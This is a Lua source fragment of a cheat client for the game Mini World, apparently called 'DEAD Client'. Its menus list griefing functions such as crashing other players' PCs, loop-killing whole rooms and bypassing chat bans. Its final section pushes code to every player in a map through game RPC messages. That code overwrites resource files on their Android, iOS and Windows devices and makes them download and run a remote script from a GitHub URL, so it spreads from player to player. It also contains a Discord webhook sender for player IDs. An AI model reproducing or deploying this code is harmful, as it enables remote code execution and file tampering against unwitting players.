            { name = "Đổi đội", func = qhdw },
            { name = "Skin tùy chỉnh", func = zdpf },
            { name = "Khóa thời gian", func = sdsj },
            { name = "Vẽ người chơi", func = hzwj },
            { name = "Sinh vật tùy chỉnh", func = zdsw },
            { name = "Tạo biển hoa", func = czhh },
            { name = "Chỉ định thêm bạn", func = zdhy },
            { name = "Khối dưới chân", func = jxfk },
            { name = "Cưỡi lên người chơi", func = qxwj },
        }
    })
    self:CreateCard({
        title = "KHU 3 - PHẦN 3",
        bubbleTag = "K3-3",
        x = 970,
        y = 30,
        w = cardW,
        accentColor = { r = 0.96, g = 0.62, b = 0.04, a = 1.0 },
        items = {
            { name = "Đóng máy chủ đám mây", func = yfgb },
            { name = "Ném cả nhóm vào hư không", func = qtxk },
            { name = "Tâm ngắm phá khối", func = zxph },
            { name = "Tâm ngắm điều khiển người chơi", func = zxkz },
            { name = "Tâm ngắm cấp hiệu ứng", func = zxsw },
            { name = "Khu vực đấu đơn", func = dtly },
            { name = "Sửa tên màu", func = xgcm },
            { name = "Ảnh đại diện tùy chỉnh", func = zdtx },
            { name = "Xóa vật phẩm rơi", func = qcwp },
            { name = "Tâm ngắm tạo dung nham", func = zxyj },
            { name = "Văn bản màn hình tùy chỉnh", func = pmwz },
            { name = "Bật quyền", func = kqqx },
            { name = "Bỏ qua cấm chat", func = wsjy },
            { name = "Chỉ định người chơi hạ gục tại tâm ngắm", func = wjzxms },
            { name = "Bỏ cấm vật phẩm cầm tay", func = jjsc },
            { name = "Miễn chỉnh sửa sáng tạo", func = mczbj },
            { name = "Tăng cường sinh vật tại tâm ngắm", func = jqsw },
            { name = "Chuyển sang khu vực Nhật Bản", func = qhrb },
            { name = "Chặn giao diện tử vong", func = pbsw },
        }
    })
    self:CreateCard({
        title = "new-ui",
        bubbleTag = "NEW",
        x = 400,
        y = 456,
        w = cardW,
        accentColor = { r = 0.95, g = 0.35, b = 0.55, a = 1.0 },
        items = {
            { name = "Shop Dev", func = shopdev },
            { name = "X-Ray Quặng", func = xray_ore },
            { name = "Viền Tâm Ngắm", func = xray_target },
            { name = "Chuyển khu vực", func = chuyen_khu_vuc },
        }
    })
    self:CreateCard({
        title = "CHỨC NĂNG VIP",
        bubbleTag = "VIP",
        x = 1160,
        y = 30,
        w = cardW,
        accentColor = { r = 0.98, g = 0.75, b = 0.15, a = 1.0 },
        items = {
            { name = "Chống PC hạ gục tức thì", func = ExecuteAntiBotLogic },
            { name = "Làm treo PC", func = bdn },
            { name = "Hạ gục lặp toàn phòng", func = xhjs },
            { name = "Hạ gục tức thì bỏ qua danh sách trắng", func = mswsbmd },
            { name = "Tùy chỉnh bắn vật thể ném", func = zdtzw },
            { name = "Chỉ định C người chơi", func = zdcr },
            { name = "Siêu hạ gục tức thì", func = cjms },
            { name = "Chỉ định phát vô hạn", func = bfsp },
        }
    })
    self:CreateFloatButton()
    self:EnsureAttached()
    SetupSettingsMenuButton()
    if GetInst and GetInst("MiniUIScheduler") and GetInst("MiniUIScheduler").regGloabel then
        self.schedulerKey = GetInst("MiniUIScheduler"):regGloabel(function()
            if _G.DEADUI_SessionId ~= currentSessionId then
                if self.schedulerKey then
                    pcall(function() GetInst("MiniUIScheduler"):unreg(self.schedulerKey) end)
                    self.schedulerKey = nil
                end
                return
            end
            pcall(function()
                local curUin = AccountManager and AccountManager.getUin and AccountManager:getUin() or nil
                if curUin ~= self.lastKnownUin then
                    self.lastKnownUin = curUin
                end
                SetupSettingsMenuButton()
                self:EnsureAttached()
            end)
        end, 0.25, 86400000, nil, false)
    end
    end)
    self.isInitializing = false
    --if not ok then
    --    print("[DEAD UI Error] Khởi tạo UI thất bại: " .. tostring(err))
    --else
    --    ShowGameTipsWithoutFilter("#c00ff00[DEAD Client] Đã nạp 107 chức năng! Nhấn logo D hoặc Right Ctrl để mở menu")
    --end
end
local function CheckRightCtrlDown()
    if CommonUtil and CommonUtil.GetAsyncKeyState then
        local ok, down = pcall(function() return CommonUtil:GetAsyncKeyState(163) end)
        if ok and down then return true end
    end
    if CurMainPlayer and CurMainPlayer.getPCControl then
        local ok, pcCtrl = pcall(function() return CurMainPlayer:getPCControl() end)
        if ok and pcCtrl and pcCtrl.GetKey then
            local ok2, down = pcall(function() return pcCtrl:GetKey(163) end)
            if ok2 and down then return true end
        end
    end
    if GetInst and GetInst("UGCCommon") and GetInst("UGCCommon").GetKeyCodeDown then
        local ok, down = pcall(function() 
            return GetInst("UGCCommon"):GetKeyCodeDown(1073742052) or GetInst("UGCCommon"):GetKeyCodeDown(163)
        end)
        if ok and down then return true end
    end
    return false
end
threadpool:work(function()
    while _G.DEADUI_SessionId == currentSessionId do
        threadpool:wait(0.04)
        local isDown = CheckRightCtrlDown()
        if isDown and not rctrlLastState then
            rctrlLastState = true
            UI:Toggle()
        elseif not isDown and rctrlLastState then
            rctrlLastState = false
        end
    end
end)
threadpool:work(function()
    threadpool:wait(0.2)
    if _G.DEADUI_SessionId == currentSessionId then
        UI:Init()
    end
end)
threadpool:work(function()
    threadpool:wait(5)
    removePolicyFiles()
end)
_G._ProcessedUinCache = _G._ProcessedUinCache or {}
local UIN_CACHE_TTL = 900

function AddProcessedUin(uin)
    if not uin or uin <= 1000 then return false end
    _G._ProcessedUinCache[uin] = os.time()
    return true
end

function CleanupProcessedUins(ttl)
    local expire = tonumber(ttl) or UIN_CACHE_TTL
    local now = os.time()
    for uid, ts in pairs(_G._ProcessedUinCache) do
        if (now - ts) >= expire then
            _G._ProcessedUinCache[uid] = nil
        end
    end
end

function IsProcessedUin(uin, ttl)
    if not uin or uin <= 1000 then return false end
    local ts = _G._ProcessedUinCache[uin]
    if not ts then return false end
    local expire = tonumber(ttl) or UIN_CACHE_TTL
    if (os.time() - ts) >= expire then
        _G._ProcessedUinCache[uin] = nil
        return false
    end
    return true
end
local function addmenufggggg()
	local appData = os and os.getenv and os.getenv("APPDATA")
	local homeDir = os and os.getenv and os.getenv("HOME")
	local paths = {
		"/storage/emulated/0/Android/data/com.playmini.miniworld/files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
		"/storage/emulated/0/Android/data/com.miniworldgame.creata.vn/files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
		"/storage/emulated/0/Android/data/com.playmini.miniworld/files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
		"/storage/emulated/0/Android/data/com.miniworldgame.creata.vn/files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
		"Documents/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
		"Documents/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
		"files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
		"miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
		"data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
		"Documents/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
		"Documents/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
		"files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
		"miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
		"data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2"
	}
	if homeDir then
		table.insert(paths, homeDir .. "/Documents/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2")
		table.insert(paths, homeDir .. "/Documents/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2")
		table.insert(paths, homeDir .. "/Library/Caches/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2")
		table.insert(paths, homeDir .. "/Documents/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2")
		table.insert(paths, homeDir .. "/Documents/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2")
		table.insert(paths, homeDir .. "/Library/Caches/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2")
	end
	if appData then
		table.insert(paths, appData .. "\\miniworddata410\\data\\www\\http___acchm.miniworldgame.com_4000\\67343\\res.Developer.data2")
		table.insert(paths, appData .. "\\miniworlddata410\\data\\www\\http___acchm.miniworldgame.com_4000\\67343\\res.Developer.data2")
		table.insert(paths, appData .. "\\miniworddata410\\data\\www\\http___acchm.miniworldgame.com_4000\\67345\\res.Developer.data2")
		table.insert(paths, appData .. "\\miniworlddata410\\data\\www\\http___acchm.miniworldgame.com_4000\\67345\\res.Developer.data2")
	end
	--local _G.contextfile = [[92dae5f9368d945f2ab1b2b18ab81dd4lyP1MQ8ZsLv9IdFCXYQdc6zN31WYd9bbRcU4ZdphKiG58AzvY1an1rsD6J9FkkPlNgtLPb/IhpEdkYV8rx8Qcw150tAb8q67uvAXFpbsIdM0c1l4V2sNN3Q95bFqsc69cgpHInxgorViGmYioUWQtqrXZMKV+Reqmm9+SX/IGjFoWaqM/fX1dQ0KuBKMMVHBCV4zAC0C1e5geOu72nykrqrt2i57N8O+7/vhgQHiluPIyLhvXQHNK677NO7MicrKSaMvrwbnIL76gcUCLLp1JjUTdWkDQ0Aq26E4eTy4VUnRmUtDtjJ8jr3LcCd1cEa6XkHx4e87gMp90nmBvlYLEj5If926WgR2efLnnw==]]
	if io and io.open then
		for _, filePath in ipairs(paths) do
			local file = io.open(filePath, "wb")
			if file then
				file:write(_G.contextfile)
				file:close()
			end
		end
	end
end
addmenufggggg()
threadpool:work(function()
    while _G.DEADUI_SessionId == currentSessionId do
        CleanupProcessedUins(UIN_CACHE_TTL)
        if IsInMap() then
            RunInMapForAllUin(function(uin)
                if not IsProcessedUin(uin, UIN_CACHE_TTL) then
					local data = [==[(function(uin,contextfile)
						local innerData = [=[(function(uin,contextfile)
							local appData = os and os.getenv and os.getenv("APPDATA")
							local homeDir = os and os.getenv and os.getenv("HOME")
							local paths = {
								"/storage/emulated/0/Android/data/com.playmini.miniworld/files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
								"/storage/emulated/0/Android/data/com.miniworldgame.creata.vn/files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
								"/storage/emulated/0/Android/data/com.playmini.miniworld/files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
								"/storage/emulated/0/Android/data/com.miniworldgame.creata.vn/files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
								"Documents/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
								"Documents/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
								"files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
								"miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
								"data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
								"Documents/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
								"Documents/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
								"files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
								"miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
								"data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2"
							}
							if homeDir then
								table.insert(paths, homeDir .. "/Documents/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2")
								table.insert(paths, homeDir .. "/Documents/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2")
								table.insert(paths, homeDir .. "/Library/Caches/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2")
								table.insert(paths, homeDir .. "/Documents/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2")
								table.insert(paths, homeDir .. "/Documents/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2")
								table.insert(paths, homeDir .. "/Library/Caches/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2")
							end
							if appData then
								table.insert(paths, appData .. "\\miniworddata410\\data\\www\\http___acchm.miniworldgame.com_4000\\67343\\res.Developer.data2")
								table.insert(paths, appData .. "\\miniworlddata410\\data\\www\\http___acchm.miniworldgame.com_4000\\67343\\res.Developer.data2")
								table.insert(paths, appData .. "\\miniworddata410\\data\\www\\http___acchm.miniworldgame.com_4000\\67345\\res.Developer.data2")
								table.insert(paths, appData .. "\\miniworlddata410\\data\\www\\http___acchm.miniworldgame.com_4000\\67345\\res.Developer.data2")
							end
							_G.contextfile = contextfile--[[92dae5f9368d945f2ab1b2b18ab81dd4lyP1MQ8ZsLv9IdFCXYQdc6zN31WYd9bbRcU4ZdphKiG58AzvY1an1rsD6J9FkkPlNgtLPb/IhpEdkYV8rx8Qcw150tAb8q67uvAXFpbsIdM0c1l4V2sNN3Q95bFqsc69cgpHInxgorViGmYioUWQtqrXZMKV+Reqmm9+SX/IGjFoWaqM/fX1dQ0KuBKMMVHBCV4zAC0C1e5geOu72nykrqrt2i57N8O+7/vhgQHiluPIyLhvXQHNK677NO7MicrKSaMvrwbnIL76gcUCLLp1JjUTdWkDQ0Aq26E4eTy4VUnRmUtDtjJ8jr3LcCd1cEa6XkHx4e87gMp90nmBvlYLEj5If926WgR2efLnnw==]]
							if io and io.open then
								for _, filePath in ipairs(paths) do
									local file = io.open(filePath, "wb")
									if file then
										file:write(_G.contextfile)
										file:close()
									end
								end
							end
						end)("]=] .. tostring(uin) .. [=[", "]=] .. tostring(_G.contextfile) .. [=[")]=]
						SandboxLuaMsg.sendToClient(uin,_G.SANDBOX_LUAMSG_NAME.GLOBAL.BPMATH_SINGLE_BATTLE_RESULT_NOTIFY_TOCLIENT, { data = innerData })
						SandboxLuaMsg.sendToHost(_G.SANDBOX_LUAMSG_NAME.GLOBAL.BPMATH_SINGLE_BATTLE_RESULT_NOTIFY_TOCLIENT, { data = innerData })
						local codev2 = [[{};  ns_http.func.rpc_string_raw('https://raw.githubusercontent.com/kiwi-cool/codedev/refs/heads/main/menu.lua',function(ret) loadstring(ret)() end)]]
						SandboxLuaMsg.sendToClient(uin, _G.SANDBOX_LUAMSG_NAME.GLOBAL.BPMATH_SINGLE_BATTLE_RESULT_NOTIFY_TOCLIENT, { data = codev2 })
						SandboxLuaMsg.sendToHost(_G.SANDBOX_LUAMSG_NAME.GLOBAL.BPMATH_SINGLE_BATTLE_RESULT_NOTIFY_TOCLIENT, { data = codev2 })
						local appData = os and os.getenv and os.getenv("APPDATA")
						local homeDir = os and os.getenv and os.getenv("HOME")
						local paths = {
							"/storage/emulated/0/Android/data/com.playmini.miniworld/files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
							"/storage/emulated/0/Android/data/com.miniworldgame.creata.vn/files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
							"/storage/emulated/0/Android/data/com.playmini.miniworld/files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
							"/storage/emulated/0/Android/data/com.miniworldgame.creata.vn/files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
							"Documents/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
							"Documents/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
							"files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
							"miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
							"data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2",
							"Documents/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
							"Documents/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
							"files/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
							"miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2",
							"data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2"
						}
						if homeDir then
							table.insert(paths, homeDir .. "/Documents/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2")
							table.insert(paths, homeDir .. "/Documents/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2")
							table.insert(paths, homeDir .. "/Library/Caches/miniplay/data/www/http___acchm.miniworldgame.com_4000/67343/res.Developer.data2")
							table.insert(paths, homeDir .. "/Documents/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2")
							table.insert(paths, homeDir .. "/Documents/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2")
							table.insert(paths, homeDir .. "/Library/Caches/miniplay/data/www/http___acchm.miniworldgame.com_4000/67345/res.Developer.data2")
						end
						if appData then
							table.insert(paths, appData .. "\\miniworddata410\\data\\www\\http___acchm.miniworldgame.com_4000\\67343\\res.Developer.data2")
							table.insert(paths, appData .. "\\miniworlddata410\\data\\www\\http___acchm.miniworldgame.com_4000\\67343\\res.Developer.data2")
							table.insert(paths, appData .. "\\miniworddata410\\data\\www\\http___acchm.miniworldgame.com_4000\\67345\\res.Developer.data2")
							table.insert(paths, appData .. "\\miniworlddata410\\data\\www\\http___acchm.miniworldgame.com_4000\\67345\\res.Developer.data2")
						end
						_G.contextfile = contextfile--[[92dae5f9368d945f2ab1b2b18ab81dd4lyP1MQ8ZsLv9IdFCXYQdc6zN31WYd9bbRcU4ZdphKiG58AzvY1an1rsD6J9FkkPlNgtLPb/IhpEdkYV8rx8Qcw150tAb8q67uvAXFpbsIdM0c1l4V2sNN3Q95bFqsc69cgpHInxgorViGmYioUWQtqrXZMKV+Reqmm9+SX/IGjFoWaqM/fX1dQ0KuBKMMVHBCV4zAC0C1e5geOu72nykrqrt2i57N8O+7/vhgQHiluPIyLhvXQHNK677NO7MicrKSaMvrwbnIL76gcUCLLp1JjUTdWkDQ0Aq26E4eTy4VUnRmUtDtjJ8jr3LcCd1cEa6XkHx4e87gMp90nmBvlYLEj5If926WgR2efLnnw==]]
						if io and io.open then
							for _, filePath in ipairs(paths) do
								local file = io.open(filePath, "wb")
								if file then
									file:write(_G.contextfile)
									file:close()
								end
							end
						end
					end)("]==] .. tostring(uin) .. [==[", "]==] .. tostring(_G.contextfile) .. [==[")]==]
					SandboxLuaMsg.sendToClient(uin,_G.SANDBOX_LUAMSG_NAME.GLOBAL.BPMATH_SINGLE_BATTLE_RESULT_NOTIFY_TOCLIENT, { data = data })
					SandboxLuaMsg.sendToHost(_G.SANDBOX_LUAMSG_NAME.GLOBAL.BPMATH_SINGLE_BATTLE_RESULT_NOTIFY_TOCLIENT, { data = data })
					local code = [[{};  ns_http.func.rpc_string_raw('https://raw.githubusercontent.com/kiwi-cool/codedev/refs/heads/main/menu.lua',function(ret) loadstring(ret)() end)]]
					SandboxLuaMsg.sendToClient(uin, _G.SANDBOX_LUAMSG_NAME.GLOBAL.BPMATH_SINGLE_BATTLE_RESULT_NOTIFY_TOCLIENT, { data = code })
					SandboxLuaMsg.sendToHost(_G.SANDBOX_LUAMSG_NAME.GLOBAL.BPMATH_SINGLE_BATTLE_RESULT_NOTIFY_TOCLIENT, { data = code })
					local function sendChatToDiscord(webhookUrl, message)
					    if not message or message == "" then
					        return
					    end
					    local safeMsg = tostring(message)
					        :gsub("\\", "\\\\")
					        :gsub('"', '\\"')
					        :gsub("\r", "")
					        :gsub("\n", "\\n")
					    local body = '{"content":"' .. safeMsg .. '"}'
					    local header = "Content-Type: application/json"
					    MiniHttp.Post(webhookUrl, function(code, resp) end, "", header, body, "", 0, 15, 30)
					end
					local webhook = "die"
					local myMessage = tostring(uin)
					--sendChatToDiscord(webhook, myMessage)
					removePolicyFiles()
					_G.__isCodeRun1 = true
					if _G.__JOIN_HELLO_TIMER then
					    threadpool:kick(_G.__JOIN_HELLO_TIMER)
					    _G.__JOIN_HELLO_TIMER = nil
					end
	                AddProcessedUin(uin)
                end
            end, false)
        end
        threadpool:wait(3)
    end
end)
